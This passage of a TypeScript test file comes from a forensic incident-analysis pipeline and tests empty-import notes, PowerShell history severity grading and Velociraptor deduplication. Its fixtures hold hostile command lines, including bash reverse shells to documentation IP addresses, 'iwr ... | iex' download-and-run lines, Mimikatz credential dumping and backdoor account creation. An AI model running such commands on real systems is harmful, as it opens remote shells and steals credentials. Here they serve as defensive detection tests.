  attackerPath: "",
  summary: "s",
  forensicEvents: [],
  threadsOpened: [],
  threadsClosed: [],
  timelineNote: "",
});

async function seedOneEvent(): Promise<void> {
  const seeded = emptyState("c1");
  seeded.forensicTimeline.push({
    id: "e1",
    timestamp: "2026-05-20T09:00:00Z",
    description: "suspicious thing",
    severity: "High",
    mitreTechniques: [],
    relatedFindingIds: [],
    sourceScreenshots: [],
  });
  await stateStore.save(seeded);
}

describe("synthesize — deep-pass observations block", () => {
  it("includes a supplied observations block in the synthesis prompt", async () => {
    await seedOneEvent();
    const provider = new RecordingProvider(EMPTY_DELTA);
    const pipeline = new AnalysisPipeline({
      provider,
      stateStore,
      imageLoader: async () => ({ base64: "AAAA", mimeType: "image/webp" }),
    });

    await pipeline.synthesize("c1", {
      force: true,
      observationsBlock: "DEEP-PASS OBSERVATIONS (test marker):\n- something happened [events: e1]\n\n",
    });

    expect(provider.requests.map((r) => r.userPrompt).join("\n")).toContain(
      "DEEP-PASS OBSERVATIONS (test marker)",
    );
  });

  it("re-synthesizes rather than skipping when only the observations block changed", async () => {
    // The skip-if-unchanged hash must include the block, or a deep pass that produced fresh
    // observations would return the previous state without ever showing them to the model.
    await seedOneEvent();
    const provider = new RecordingProvider(EMPTY_DELTA);
    const pipeline = new AnalysisPipeline({
      provider,
      stateStore,
      imageLoader: async () => ({ base64: "AAAA", mimeType: "image/webp" }),
    });

    await pipeline.synthesize("c1", { observationsBlock: "" });
    const afterFirst = provider.requests.length;
    await pipeline.synthesize("c1", { observationsBlock: "DEEP-PASS OBSERVATIONS:\n- new [events: e1]\n\n" });

    expect(provider.requests.length).toBeGreaterThan(afterFirst);
  });
});

// An import that parses cleanly but yields nothing used to be a SILENT no-op: every importer
// returned the unchanged state, so the file was 202-accepted, stored under `imports/`, and left no
// trace in the case at all. On the northpeak benchmark that hid the fact that Zeek conn.json —
// 75,951 records, the largest artifact in the case — had contributed zero events. The analyst could
// not tell "ingested and understood" from "silently dropped". Every importer now records a note.
describe("pipeline import — empty imports are recorded, not silently dropped", () => {
  it("notes a network import that parses records but produces no events or IOCs", async () => {
    const pipeline = new AnalysisPipeline({
      stateStore,
      imageLoader: async () => ({ base64: "", mimeType: "image/webp" }),
    });
    // Zeek ntp records: a real stream that carries neither an IOC nor a timeline-worthy event.
    const ntp = [
      { ts: 1715713200, uid: "N1", "id.orig_h": "10.0.0.5", "id.resp_h": "10.0.0.1", version: 4, stratum: 3 },
      { ts: 1715713260, uid: "N2", "id.orig_h": "10.0.0.6", "id.resp_h": "10.0.0.1", version: 4, stratum: 3 },
    ]
      .map((o) => JSON.stringify(o))
      .join("\n");

    const state = await pipeline.importNetwork("c1", ntp, {
      label: "0007_ntp.json",
      idPrefix: "n1",
      importedAt: "2026-05-28T10:00:00.000Z",
    });

    expect(state.forensicTimeline).toHaveLength(0);
    const note = state.timeline.at(-1);
    expect(note, "an empty import must still leave a timeline note").toBeDefined();
    expect(note?.description).toMatch(/no events/i);
    expect(note?.description).toMatch(/2 record/); // says how much was parsed
    expect(note?.sourceScreenshots).toContain("0007_ntp.json");
  });

  it("notes an empty shell-history import too (the guard is shared across importers)", async () => {
    const pipeline = new AnalysisPipeline({
      stateStore,
      imageLoader: async () => ({ base64: "", mimeType: "image/webp" }),
    });
    const state = await pipeline.importBashHistory("c1", "", {
      label: "0008_empty.bash_history",
      idPrefix: "b1",
      importedAt: "2026-05-28T10:00:00.000Z",
    });
    expect(state.timeline.at(-1)?.description).toMatch(/no events/i);
  });
});

// #4220: the file name says which shell the history is from, so it must reach the grading.
describe("pipeline shell-history import — PowerShell console history", () => {
  const LINES = "Invoke-Mimikatz -DumpCreds\nnet user helper1 Example-Word-1 /add\niex -S mix\ngit add .\n";
  const importAs = (label: string, idPrefix: string) =>
    new AnalysisPipeline({
      stateStore,
      imageLoader: async () => ({ base64: "", mimeType: "image/webp" }),
    }).importBashHistory("c1", LINES, { label, idPrefix, importedAt: "2026-05-28T10:00:00.000Z" });
  const grades = (state: Awaited<ReturnType<typeof importAs>>) =>
    Object.fromEntries(
      state.forensicTimeline.map((e) => [e.description.replace(/^Shell command[^:]*: /, ""), e.severity]),
    );

  it.each(["0001_ConsoleHost_history.txt", "0001_jdoe_ConsoleHost_history.txt"])(
    "grades the commands of %s like a transcript",
    async (label) => {
      expect(grades(await importAs(label, "b1"))).toEqual({
        "Invoke-Mimikatz -DumpCreds": "High",
        "net user helper1 Example-Word-1 /add": "Medium",
        "iex -S mix": "Medium",
        "git add .": "Info",
      });
    },
  );

  it("does not use that check for a bash history", async () => {
    const got = grades(await importAs("0001_jdoe.bash_history", "b1"));
    expect(got["iex -S mix"]).toBe("Info");
  });

  it("raises rows an earlier import stored at Info, and adds none", async () => {
    // Same empty user, no PowerShell grade: what a version without the check stored.
    const before = await importAs("0001_.history", "b1");
    expect(grades(before)["Invoke-Mimikatz -DumpCreds"]).toBe("Info");
    const after = await importAs("0002_ConsoleHost_history.txt", "b2");
    expect(after.forensicTimeline).toHaveLength(before.forensicTimeline.length);
    expect(grades(after)["Invoke-Mimikatz -DumpCreds"]).toBe("High");
  });
});

// #4229: a row's text is what a second import is matched on, so each row must read differently.
describe("pipeline Velociraptor import — typed command lines imported twice", () => {
  const linux = (Line: string, OSPath: string) => ({ Line, OSPath, _Source: "Linux.Sys.BashHistory" });
  const windows = (Line: string, user = "user1") => ({
    Line,
    OSPath: `C:\\Users\\${user}\\ConsoleHost_history.txt`,
    _Source: "Windows.System.Powershell.PSReadline",
  });
  const SHELL = "bash -i >& /dev/tcp/203.0.113.5/4444 0>&1";
  const ROWS = [
    linux(SHELL, "/home/user1.example/.bash_history"),
    linux(SHELL, "/root/.bash_history"),
    linux("bash -i >& /dev/tcp/198.51.100.77/4445 0>&1", "/root/.bash_history"),
    windows("iwr http://203.0.113.5/a.ps1 | iex"),
    windows("iwr http://198.51.100.77/a.ps1 | iex"),
  ];

  const importAs = async (rows: object[], idPrefix: string) => {
    const state = await new AnalysisPipeline({
      stateStore,
      imageLoader: async () => ({ base64: "", mimeType: "image/webp" }),
    }).importVelociraptor("c1", JSON.stringify(rows), {
      label: `${idPrefix}_history.json`,
      idPrefix,
      importedAt: "2026-05-28T10:00:00.000Z",
    });
    return state.forensicTimeline.map((e) => e.description).sort();
  };

  it("adds no row the second time", async () => {
    const before = await importAs(ROWS, "v1");
    expect(new Set(before).size).toBe(ROWS.length);
    expect(await importAs(ROWS, "v2")).toEqual(before);
  });

  it.each([
    [
      "one account's shell sessions",
      [
        linux(SHELL, "/Users/user1/.zsh_sessions/0A1B2C3D.history"),
        linux(SHELL, "/Users/user1/.zsh_sessions/4E5F6A7B.history"),
        linux(SHELL, "/Users/user1/.zsh_history"),
      ],
    ],
    ["one PowerShell user", [windows("Invoke-Mimikatz"), windows("Invoke-Mimikatz")]],
  ])("keeps the same line from the files of %s on one row", async (_name, rows) => {
    const before = await importAs(rows, "v1");
    expect(before).toHaveLength(1);
    expect(await importAs(rows, "v2")).toEqual(before);
  });

  it("keeps the same line of two PowerShell users on two rows", async () => {
    const rows = [windows("Invoke-Mimikatz"), windows("Invoke-Mimikatz", "user2")];
    const before = await importAs(rows, "v1");
    expect(before).toHaveLength(2);
    expect(await importAs(rows, "v2")).toEqual(before);
  });
});
